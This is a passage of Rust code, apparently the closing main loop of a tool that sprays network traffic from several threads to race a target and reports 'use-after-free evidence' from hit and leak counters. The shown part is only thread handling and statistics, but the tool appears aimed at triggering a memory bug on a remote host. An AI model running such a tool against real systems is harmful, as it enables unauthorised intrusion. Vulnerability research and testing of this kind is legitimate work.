        handles.push(std::thread::spawn(move || Sprayer { race: r, _index: i }.run()));
    }

    let start = Instant::now();
    let stop_at = start + Duration::from_secs(race.cfg.duration);
    while Instant::now() < stop_at && !STOP.load(Ordering::SeqCst) {
        std::thread::sleep(Duration::from_secs(1));
        let st = race.stats.lock().unwrap();
        println!("attempts: {} synacks: {} hits: {}", st.attempts, st.synacks, st.hits);
    }

    STOP.store(true, Ordering::SeqCst);
    for h in handles { let _ = h.join(); }
    if let Some(pcap) = race.pcap.as_ref() {
        let mut pcap = pcap.lock().unwrap();
        pcap.close();
    }
    let st = race.stats.lock().unwrap();
    println!("finished: attempts={} completed={} synacks={} hits={} anomalies={} leaks={} malformed={}",
             st.attempts, st.completed, st.synacks, st.hits, st.anomalies, st.leaks, st.malformed);
    if st.hits > 0 || st.leaks > 0 {
        println!("[+] use-after-free evidence observed on the target.");
        std::process::exit(0);
    } else {
        println!("[-] no use-after-free evidence in this run.");
        std::process::exit(3);
    }
}
